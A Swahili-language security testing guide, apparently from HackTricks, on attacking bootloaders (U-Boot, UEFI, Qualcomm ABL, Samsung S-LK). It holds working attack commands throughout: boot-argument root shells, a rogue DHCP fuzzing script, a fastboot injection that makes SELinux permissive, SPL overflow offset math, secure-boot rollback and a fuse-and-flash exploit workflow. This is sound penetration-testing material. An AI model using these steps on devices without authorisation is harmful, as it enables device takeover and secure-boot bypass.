# <span class="translation-source-anchor" id="bootloader-testing"></span>Upimaji wa Bootloader

{{#include ../../banners/hacktricks-training.md}}

Hatua zifuatazo zinapendekezwa kwa kurekebisha mipangilio ya kuwasha kifaa na kupima bootloader kama vile U-Boot na vipakiaji vya aina ya UEFI. Lenga kupata utekelezaji wa msimbo mapema, kutathmini ulinzi dhidi ya saini zisizoidhinishwa/urejeshaji wa toleo la zamani, na kutumia vibaya njia za urejeshaji au kuwasha kupitia mtandao.

Vinavyohusiana: Kukwepa secure boot ya MediaTek kwa kubandika bl2_ext:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>Mafanikio ya haraka ya U-Boot na matumizi mabaya ya mazingira

1. Fikia ganda la mkalimani
   - Wakati wa kuwasha, bonyeza kitufe kinachojulikana cha kusitisha (mara nyingi kitufe chochote, 0, nafasi, au mfuatano maalum wa ubao) kabla `bootcmd` haijatekelezwa ili ufikie kidokezo cha U-Boot.<sup>[[1]](#references)</sup>

2. Kagua hali ya kuwasha na vigeu
   - Amri muhimu:
     - `printenv` (tupa mazingira)
     - `bdinfo` (maelezo ya ubao, anwani za kumbukumbu)
     - `help bootm; help booti; help bootz` (mbinu zinazotumika za kuwasha kernel)
     - `help ext4load; help fatload; help tftpboot` (vipakiaji vinavyopatikana)

3. Rekebisha hoja za kuwasha ili kupata ganda la root
   - Ongeza `init=/bin/sh` ili kernel ifungue ganda badala ya init ya kawaida:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Washa kupitia mtandao kutoka kwa seva yako ya TFTP
   - Sanidi mtandao na upakue picha ya kernel/fit kutoka LAN:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Hifadhi mabadiliko kupitia mazingira
   - Ikiwa hifadhi ya mazingira haijalindwa dhidi ya maandishi, unaweza kuhifadhi udhibiti:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Angalia vigeu kama `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` vinavyoathiri njia za kurejea. Thamani zisizosahihi zinaweza kuruhusu kusitisha kuwasha mara kwa mara na kufikia ganda.

6. Angalia vipengele vya utatuzi/vy visivyo salama
   - Tafuta: `bootdelay` > 0, `autoboot` imezimwa, `usb start; fatload usb 0:1 ...` isiyo na vizuizi, uwezo wa kutumia `loady`/`loads` kupitia serial, `env import` kutoka kwenye hifadhi isiyoaminika, na kernel/ramdisk zinazopakiwa bila kukagua saini.

7. Upimaji wa picha/uthibitishaji wa U-Boot
   - Ikiwa jukwaa linadai kuwa na secure/verified boot kwa kutumia picha za FIT, jaribu picha zisizosainiwa na zilizochezewa:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - Kutokuwepo kwa `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` au tabia ya zamani ya `verify=n` mara nyingi huruhusu kuwasha payload yoyote.
   - Usiishie kwenye matokeo rahisi ya ruhusu/kataa: utafiti wa hivi majuzi kuhusu FIT ulionyesha kuwa njia yenyewe ya uthibitishaji inaweza kuwa sehemu ya mashambulizi kabla ya uthibitishaji. Jaribu kwa makusudi hali hasi za data ya FIT iliyohifadhiwa nje (`data-offset`, `data-position`, `data-size`), uteuzi wa usanidi uliotiwa saini, `loadables`, na ushughulikiaji wa overlay / `extra-conf`.
   - Ikiwa una mti wa chanzo unaolingana, `test/vboot/vboot_test.sh` ni njia ya haraka ya kuiga tabia ya uthibitishaji wa FIT katika sandbox ya U-Boot kabla ya kugusa maunzi halisi.<sup>[[10]](#references)</sup>

8. Uanzishaji wa Kawaida (`bootstd`), `extlinux`, na mtiririko wa uanzishaji wa hati
   - Katika miundo ya kisasa ya U-Boot, `bootcmd` mara nyingi huwa kifungashio tu kinachozunguka Uanzishaji wa Kawaida. Hii inamaanisha kuwa midia inayoweza kuandikwa, PXE, au flash ya SPI inaweza kuwa mpaka halisi wa uaminifu hata wakati mazingira yanayoonekana yanaonekana yasiyo na madhara.
   - bootmeth ya `extlinux` hutafuta `extlinux/extlinux.conf` chini ya `/` na `/boot`; bootmeth ya hati hutafuta `boot.scr.uimg` kwanza, kisha `boot.scr`. Katika uanzishaji wa mtandao, jina la faili ya hati linaweza kutoka kwa `boot_script_dhcp`.
   - Amri muhimu za uchunguzi:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Matukio ya matumizi mabaya ya kujaribu: midia ya USB/SD inayodhibitiwa na mshambulizi iliyo mapema zaidi katika `boot_targets`, `/boot/extlinux/extlinux.conf` inayoweza kuandikwa, TFTP hasidi inayotoa `boot.scr`, au utekelezaji wa hati kupitia SPI kwa kutumia `script_offset_f`.
   - Ikiwa jukwaa linategemea uthibitishaji wa FIT, hakikisha usanidi umetiwa saini katika kiwango cha usanidi, si kwa kila picha pekee; `required-mode=all` ina nguvu zaidi kuliko kukubali ufunguo wowote mmoja unaohitajika.

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>Data ya nje ya FIT ya SPL inayonakiliwa kabla ya uthibitishaji

Kwa upakiaji wa SPL FIT, saini ya usanidi isiyoharibika haifanyi metadata ya payload ya nje kuwa salama. U-Boot huondoa `data-position`, `data-offset`, na `data-size` kwenye sifa za usanidi zilizotiwa saini. Katika njia za `load_simple_fit()` zilizoathiriwa, SPL hukokotoa offset ya chanzo na urefu wa nakala kutoka kwenye sehemu hizo, kisha huita `info->read()` **kabla ya** kukagua heshi ya picha. Kwa hiyo, FIT iliyotengenezwa kwa hila kwenye midia ya uanzishaji inayoweza kuandikwa inaweza kubatilisha RAM bila kughushi saini. Sifa ya `load` iliyotiwa saini kwa kawaida huweka lengwa, kwa hivyo kwanza baini ikiwa nakala iliyozidi ukubwa inaweza kufikia steki au data nyingine ya udhibiti kutoka kwenye anwani hiyo.<sup>[[15]](#references)[[16]](#references)</sup>

Fuatilia kipakiaji halisi cha ubao na ramani ya kumbukumbu badala ya kudhani kuwa kuna usomaji wa flash: kipakiaji cha RAM kilichoonyeshwa kilifikia `spl_ram_load_read()` na `memcpy()`. Kwenye sehemu ya kuita, rekodi `fit_offset` na anwani yoyote ya msingi ya FIT inayoongezwa na kisomaji, urefu wa bloku wa kipakiaji (`spl_get_bl_len(info)`), upangaji wowote maalum wa fork, `read_offset` na `size` ya uhamisho zitakazotokana, `src_ptr` ya lengwa, na eneo la anwani ya kurudi iliyohifadhiwa. Kagua ikiwa eneo la chanzo lililopangwa kwa mfululizo linafunika umbali unaohitajika wa kunakili, ikiwa linaingiliana na lengwa, na ikiwa baiti kwenye nafasi ya chanzo zinaweza kutoa pointer inayoelekeza kwenye data ya FIT inayodhibitiwa na mshambulizi. [Mbinu ya jumla ya kubatilisha sehemu ya anwani ya kurudi](../../binary-exploitation/stack-overflow/ret2win/) inatumika ikiwa pointer kamili haiwezi kutimiza masharti ya upangaji ya kipakiaji.<sup>[[16]](#references)</sup>

Katika muundo wao wa majaribio wa AST2600 wa biti 32, `src_ptr` ilikuwa `0x80001000` na anwani ya kurudi iliyohifadhiwa ya `memcpy` ilikuwa `0x902ffe24`. Walitumia muundo wa juu (upstream) uliorekebishwa kwa kutumia visaidizi vya OpenBMC vya uwekaji na upangaji wa steki: kisomaji cha RAM kiliongeza msingi wa FIT wa `0x10000`, na visaidizi hivyo vilishusha offset ya chanzo hadi kwenye mpaka wa `ARCH_DMA_MINALIGN` (baiti 64). Pointer muhimu ya little-endian katika `0x902fffe4` na nakala iliyoishia baiti moja kabla zilibadilisha baiti tatu za chini tu za anwani ya kurudi iliyohifadhiwa, huku zikihifadhi baiti yake ya juu inayojulikana kuwa sifuri. Badala yake, kipakiaji cha RAM cha juu (upstream) hutumia urefu wa bloku wa baiti moja, kwa hivyo upangaji huu wa baiti 64 na njia hii ya kurekebisha kwa kubatilisha sehemu si mahitaji ya jumla ya SPL. Kokotoa upya anwani, urefu wa bloku wa kipakiaji, na ukubwa wa sehemu ya kunakili kwa kila muundo. Katika hesabu asili iliyo hapa chini, `fit_offset` inamaanisha nyongeza ya msingi wa FIT inayotumika na kisomaji cha RAM, na si lazima iwe hoja inayopitishwa kwa `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

Marekebisho ya upstream huweka mipaka kwa `data-size` ghafi na saizi ya uhamishaji **iliyolinganishwa na block** kabla ya `info->read()`. Njia yake ya overlay hupitisha uwezo halisi wa bafa, ilhali wapigaji wengine hutumia `CONFIG_SYS_BOOTM_LEN`, ambayo ni kikomo cha juu kilicholegea tu, si uthibitisho kwamba lengwa lina kiasi hicho cha kumbukumbu isiyotumika. Unapotathmini fork ya mtengenezaji, hakikisha ukaguzi huo upo na ulinganishe masafa ya kunakili yanayoruhusiwa na stack halisi ya SPL ya ubao pamoja na maeneo yaliyotengwa.<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>Eneo la hatari la uanzishaji kupitia mtandao (DHCP/PXE) na seva hasidi

9. Ujaribishaji wa mipaka ya vigezo vya PXE/DHCP
   - Ushughulikiaji wa zamani wa BOOTP/DHCP katika U-Boot umekuwa na masuala ya usalama wa kumbukumbu. Kwa mfano, CVE‑2024‑42040 inaelezea ufichuaji wa kumbukumbu kupitia majibu ya DHCP yaliyoundwa kwa makusudi, yanayoweza kuvujisha baiti kutoka kwenye kumbukumbu ya U-Boot kupitia mtandao.<sup>[[4]](#references)</sup> Jaribu njia za utekelezaji wa msimbo wa DHCP/PXE kwa thamani ndefu kupita kiasi/zilizo katika hali za ukingoni (jina la faili ya kuwasha la chaguo 67, chaguo za mtengenezaji, sehemu za faili/jina la seva) na uangalie kama kuna kukwama au uvujaji.
   - Mfano mfupi wa Scapy wa kusumbua vigezo vya kuwasha wakati wa kuwasha kupitia mtandao:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Pia hakiki kama sehemu za majina ya faili za PXE zinapitishwa kwenye mantiki ya ganda/kipakiaji bila kusafishwa zinapounganishwa na hati za utoaji wa huduma upande wa OS.

10. Majaribio ya kudunga amri kupitia seva hasidi ya DHCP
   - Sanidi huduma hasidi ya DHCP/PXE na ujaribu kudunga herufi katika sehemu za majina ya faili au chaguo ili kufikia wakalimani wa amri katika hatua za baadaye za mnyororo wa kuwasha. Kisaidizi cha DHCP cha Metasploit, `dnsmasq`, au hati maalum za Scapy zinafaa. Hakikisha kwanza umetenga mtandao wa maabara.

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>Hali za urejeshaji za ROM ya SoC zinazopuuza uanzishaji wa kawaida

SoC nyingi hutoa hali ya "loader" ya BootROM inayokubali msimbo kupitia USB/UART hata picha za flash zinapokuwa batili. Ikiwa fyuzi za secure-boot hazijachomwa, hali hii inaweza kutoa utekelezaji wa msimbo wowote mapema sana katika mnyororo.

- NXP i.MX (Hali ya Upakuaji wa Mfuatano)
  - Zana: `uuu` (mfgtools3) au `imx-usb-loader`.
  - Mfano: `imx-usb-loader u-boot.imx` ili kusukuma na kuendesha U-Boot maalum kutoka RAM.
- Allwinner (FEL)
  - Zana: `sunxi-fel`.
  - Mfano: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` au `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Zana: `rkdeveloptool`.
  - Mfano: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` ili kupakia loader na kupakia U-Boot maalum.

Tathmini kama eFuse/OTP za secure-boot za kifaa zimechomwa. Ikiwa sivyo, hali za upakuaji za BootROM mara nyingi hupita uthibitishaji wowote wa ngazi za juu (U-Boot, kernel, rootfs) kwa kutekeleza moja kwa moja payload yako ya hatua ya kwanza kutoka SRAM/DRAM.

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>Vipakiaji vya kuwasha vya UEFI/vya daraja la PC: ukaguzi wa haraka

11. Uchezewaji wa ESP, urejeshaji wa matoleo ya awali, na majaribio ya usajili wa funguo
   - Pachika Sehemu ya Mfumo wa EFI (ESP) na uangalie vipengele vya kipakiaji: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, njia za nembo za mtengenezaji.
   - Ikiwezekana, toa hali ya Secure Boot na hifadhidata za funguo kutoka kwenye mfumo wa uendeshaji:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - Ikiwa mfumo uko katika Hali ya Usanidi, unakubali usajili wa funguo bila uthibitishaji, au umetolewa na Platform Key (PK) ya majaribio/chaguomsingi (aina ya PKfail), msimamizi wa ndani au mshambulizi mwenye ufikiaji wa kimwili anaweza kusajili KEK/db yake na kufanya Secure Boot ionekane “imewezeshwa” huku akiwasha faili zozote za EFI.<sup>[[3]](#references)</sup>
   - Jaribu kuwasha kwa kutumia vipengele vya kuwasha vilivyotiwa saini vilivyorejeshwa kwenye toleo la zamani au vinavyojulikana kuwa hatarishi ikiwa orodha ya vizuizi vya Secure Boot (dbx) haijasasishwa. Ikiwa mfumo bado unaamini shim/bootmanager za zamani, mara nyingi unaweza kupakia kernel yako mwenyewe au `grub.cfg` kutoka ESP ili kupata udumifu.
   - Kwenye Windows, vifaa vilivyowekewa viraka bado vinaweza kukubali wasimamizi wa kuwasha hatarishi waliotiwa saini ikiwa mtia saini wa `Microsoft Windows Production PCA 2011` bado hayupo kwenye `dbx` ya programu dhibiti, kama ilivyoonekana katika BlackX.<sup>[[13]](#references)[[14]](#references)</sup> Njia ya kukwepa aina ya Baton Drop inaweza kusajili MOK ya mshambulizi; shim halali inaweza kisha kupakia mzigo wa EFI uliotiwa saini kwa ufunguo huo kwenye kuwasha kwa baadaye.<sup>[[12]](#references)[[13]](#references)</sup> Kubatilisha mtia saini wa zamani wa Windows baadaye hakuondoi MOK iliyosajiliwa, kwa hiyo njia inayotumia shim inaweza kuendelea ikiwa shim hiyo bado inaaminika.<sup>[[12]](#references)</sup>
   - Kabla ya kujaribu njia hii ya kurejesha toleo la awali kwenye mashine ya UEFI iliyoidhinishwa, angalia **hali halisi ya ubatilishaji wa programu dhibiti**, si historia ya masasisho ya Windows pekee.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft inatoa ukaguzi huu wa PowerShell wa kusoma tu, unaohitaji ruhusa za juu, kwa mtia saini wa 2011 katika `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` ni dalili tu: thibitisha kipengele mahususi cha kuwasha kilichotiwa saini na ubatilishaji mwingine katika maabara inayoweza kurejeshwa.<sup>[[12]](#references)[[14]](#references)</sup> Sasisho la usajili linalosubiri au cheti cha kutia saini kilichoisha muda wake si sawa na ubatilishaji wa `dbx` uliokamilika.<sup>[[13]](#references)[[14]](#references)</sup>

12. Majaribio ya kubatilisha shim / SBAT / dbx zilizopitwa na wakati
   - Shim za zamani zilizotiwa saini na Microsoft na matoleo yaliyorekebishwa na watengenezaji bado yanaweza kutumika kama njia ya bootkit ya aina ya BYOVD ikiwa vizuizi vimepitwa na wakati. Katika maabara iliyotengwa, weka shim inayojulikana kuwa hatarishi kihistoria kwenye ESP na ujaribu kufuatisha kuwasha kwa `grubx64.efi` au kernel yako mwenyewe.<sup>[[11]](#references)</sup>
   - Tathmini ya haraka:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - Ikiwa shim bado inaendeshwa licha ya kuwa kwenye orodha ya vizuizi, basi programu dhibiti/mfumo wa uendeshaji una masasisho ya `dbx` yaliyopitwa na wakati au unaamini kipakiaji kilichorekebishwa ambacho hakijawahi kurithi ulinzi wa SBAT wa toleo la awali.

13. Hitilafu za uchanganuzi wa nembo ya kuwasha (aina ya LogoFAIL)
   - Programu dhibiti kadhaa za OEM/IBV zilikuwa hatarini kwa dosari za kuchanganua picha katika DXE, zinazochakata nembo za kuwasha. Ikiwa mshambulizi anaweza kuweka picha iliyoundwa mahsusi kwenye ESP chini ya njia maalum ya mtengenezaji (kwa mfano, `\EFI\<vendor>\logo\*.bmp`) na kuwasha upya, huenda akaweza kutekeleza msimbo wakati wa hatua za awali za kuwasha hata Secure Boot ikiwa imewezeshwa. Jaribu ikiwa mfumo unakubali nembo zinazotolewa na mtumiaji na ikiwa njia hizo zinaweza kuandikiwa kutoka kwenye mfumo wa uendeshaji.<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Mapengo ya uaminifu katika Android/Qualcomm ABL + GBL (Android 16)

Kwenye vifaa vya Android 16 vinavyotumia ABL ya Qualcomm kupakia **Maktaba ya Jumla ya Kipakiaji cha Kuwasha (GBL)**, thibitisha ikiwa ABL **huthibitisha uhalisi wa** programu ya UEFI inayoipakia kutoka kwenye kizigeu cha `efisp`. Ikiwa ABL huangalia tu **uwepo** wa programu ya UEFI na haithibitishi saini, uwezo wa kuandika kwenye `efisp` huwezesha **utekelezaji wa msimbo usiosainiwa kabla ya OS kuanza** wakati wa kuwasha.<sup>[[6]](#references)[[7]](#references)</sup>

Ukaguzi wa vitendo na njia za matumizi mabaya:

- **primitive ya kuandika efisp**: Unahitaji njia ya kuandika programu maalum ya UEFI ndani ya `efisp` (huduma ya root/kiwango cha juu, hitilafu ya programu ya OEM, njia ya urejeshaji/fastboot). Bila hili, pengo la upakiaji wa GBL haliwezi kufikiwa moja kwa moja.<sup>[[6]](#references)</sup>
- **uingizaji wa hoja za fastboot OEM** (hitilafu ya ABL): Baadhi ya miundo hukubali tokeni za ziada katika `fastboot oem set-gpu-preemption` na kuziongeza kwenye cmdline ya kernel. Hili linaweza kutumika kulazimisha SELinux kuwa permissive, na hivyo kuwezesha uandikaji kwenye sehemu zilizolindwa:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  Ikiwa kifaa kimewekewa kiraka, amri inapaswa kukataa hoja za ziada.<sup>[[5]](#references)[[6]](#references)</sup>
- **Kufungua bootloader kupitia alama zinazoendelea**: Payload ya hatua ya kuwasha inaweza kubadilisha alama zinazoendelea za kufungua (kwa mfano, `is_unlocked=1`, `is_unlocked_critical=1`) ili kuiga `fastboot oem unlock` bila vizuizi vya seva/idhini ya OEM. Hali hii ya kudumu hubadilika baada ya kuwasha upya kunakofuata.<sup>[[6]](#references)</sup>

Vidokezo vya ulinzi/upimaji wa awali:

- Thibitisha kama ABL hufanya uhakiki wa sahihi kwenye payload ya GBL/UEFI kutoka `efisp`. Ikiwa sivyo, chukulia `efisp` kama sehemu ya kudumu yenye hatari kubwa.
- Fuatilia kama vidhibiti vya ABL fastboot OEM vimewekewa viraka ili **kuthibitisha idadi ya hoja** na kukataa tokeni za ziada.<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Kubatilishwa kwa callback ya upakuaji uliobanwa ya Samsung S-LK na kufuswa kwa KEY2

PoC ya S-LK hutumia njia hii ya USB ya ndani kwa Exynos `s5e8825` na `s5e9925`; jina la modeli pekee halitoshi kuthibitisha uoanifu.<sup>[[17]](#references)</sup> Hupanga loader kupitia itifaki ya upakuaji ya Odin, husogeza matokeo ya upakuaji uliobanwa hadi callback ya majibu ya USB ipatikane, kisha hubadilisha callback hiyo na kuweka kielekezi kinachoelekeza kwenye msimbo uliopangwa.<sup>[[19]](#references)</sup> Kitatuzi chake hupata callback, mpangilio wa bafa, taratibu za block-I/O na ramani inayotekelezeka kutoka kwenye picha ya LK iliyotolewa, na hukataa mipangilio isiyotarajiwa, lakini hakiwezi kuthibitisha kuwa kifaa kinaendesha picha hiyo hiyo.<sup>[[18]](#references)</sup> Tofauti na njia ya upakuaji ya BootROM ambayo haijafusiwa, mbinu hii kwanza hupata utekelezaji wa msimbo ndani ya bootloader inayoendesha, kisha hubadilisha hali yake ya uaminifu.<sup>[[19]](#references)[[21]](#references)</sup>

Tumia jalada linalolingana la bootloader ya hisa na PIT ya kifaa, pamoja na nyenzo za kusaini zinazotarajiwa na `sign_bl.py`.<sup>[[20]](#references)</sup> Kisaini hukagua utambulisho wa bidhaa wa BL/PIT na ukubwa wa sehemu kabla ya kuandika matokeo yaliyosainiwa upya .<sup>[[20]](#references)</sup> Jenga kisaini upya cha Android cha Rust cha hazina kwa kutumia Cargo kabla ya kutumia mtiririko wa kusaini.<sup>[[17]](#references)</sup> Skripti ya ujenzi huita kitatuzi cha offset na hupakia bootloader na PIT kwa loader yake; usitumie tena offset au kifurushi kutoka kwenye muundo mwingine.<sup>[[22]](#references)</sup> Ukiwa na ufikiaji wa libusb kwenye simu iliyo katika hali ya Odin, mtiririko wa kazi uliorekodiwa ni:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

Loader huthibitisha kifurushi na ramani za PIT, huita huduma ya OTP kuandika na kuwasha Secure Boot KEY2, kisha hu-flash picha za bootloader na PIT kupitia taratibu za block-I/O za LK kwa ukaguzi wa heshi ya data iliyosomwa tena.<sup>[[21]](#references)</sup> **Operesheni ya fuse hufanyika kabla ya kuflash**: hitilafu ya kuflash inayotokea baadaye inaweza kuacha hali ya uaminifu ikiwa imebadilika bila seti kamili ya picha zinazolingana.<sup>[[21]](#references)</sup> Chukulia hili kama operesheni ya mnyororo wa kuwasha inayohitaji kuzingatia uwezekano wa urejeshaji, si njia ya jumla ya kufungua majukwaa mengine ya Samsung.<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>Tahadhari kuhusu maunzi

Kuwa mwangalifu unapoingiliana na flash ya SPI/NAND wakati wa kuwasha mapema (kwa mfano, kuweka pini chini ili kupita usomaji) na kila wakati rejelea hifadhidata ya flash. Kufupisha pini kwa wakati usiofaa kunaweza kuharibu kifaa au kifaa cha kupanga programu.

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>Vidokezo na ushauri wa ziada

- Jaribu `env export -t ${loadaddr}` na `env import -t ${loadaddr}` kuhamisha blob za mazingira kati ya RAM na hifadhi; baadhi ya majukwaa huruhusu kuingiza env kutoka kwenye midia inayoweza kutolewa bila uthibitishaji.
- Kwa udumishaji kwenye mifumo inayotumia Linux inayowasha kupitia `extlinux.conf`, kurekebisha mstari wa `APPEND` (ili kuingiza `init=/bin/sh` au `rd.break`) kwenye sehemu ya kuwasha mara nyingi hutosha pale ambapo hakuna ukaguzi wa sahihi unaotekelezwa.
- Ikiwa kifaa lengwa kinatumia masasisho ya slot mbili / A/B, kagua mbinu za kuzuia urejeshaji wa toleo na kutolingana kwa slot katika [muhtasari wa uchanganuzi wa programu dhibiti](README.md) ili usikose mianya ya uaminifu inayohusu kisasishaji pekee, nje ya kipakiaji cha kuwasha chenyewe.
- Ikiwa userland inatoa `fw_printenv/fw_setenv`, hakikisha kwamba `/etc/fw_env.config` inalingana na hifadhi halisi ya env. Mipangilio isiyo sahihi ya offset inaweza kukusababisha kusoma/kuandika eneo lisilo sahihi la MTD.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Mbinu ya Upimaji wa Usalama wa Programu Dhibiti](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Kugundua LogoFAIL: Hatari za uchanganuzi wa picha wakati wa kuwasha mfumo](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: Funguo za Jukwaa Zisizoaminika Zinadhoofisha Uwashaji Salama katika Mfumo wa Ikolojia wa UEFI](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [Maelezo kuhusu CVE-2024-42040](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Kutangulia: Kufungua Xiaomi kwa kutumia mifuatano miwili isiyosafishwa](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Unyonyaji wa Qualcomm Snapdragon 8 Elite GBL unawawezesha washambuliaji kufungua vipakiaji vya kuwasha](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Muundo wa Generic Bootloader (GBL)](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: Rekebisha uenezaji wa ingizo lisiloaminika hadi kwenye mstari wa amri wa kernel](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: ongeza ukaguzi wa amri ya set-hw-fence-value](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Haifai kuwashwa: kuvunja uthibitishaji wa sahihi za FIT wa U-Boot](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Notisi ya Athari Hatarishi VU#616257 - Vipakiaji vya shim vya UEFI vilivyosainiwa na Microsoft viko hatarini kukwepwa kwa Uwashaji Salama](https://kb.cert.org/vuls/id/616257)
- [12] [UEFI bootkit ya BlackLotus: Hadithi imethibitishwa](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: UEFI bootkit inayofanana na BlackLotus](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [Jinsi ya kudhibiti ubatilishaji wa Windows Boot Manager kwa mabadiliko ya Uwashaji Salama](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [Kiraka cha U-Boot: weka kikomo cha ukubwa wa data ya nje kabla ya kuisoma](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Manufaa yaliyofichika: Kukwepa Uthibitishaji wa Sahihi katika U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: Upakiaji wa msimbo usiosainiwa kwa S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [Kitatua offset za jukwaa la S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [Kipakiaji cha Odin na kiendeshi cha fuse cha S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [Mtiririko wa kazi wa kusaini kipakiaji cha kuwasha na PIT wa S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [Payload ya kipakiaji cha S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [Hati ya ujenzi wa kipakiaji cha S-LK](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
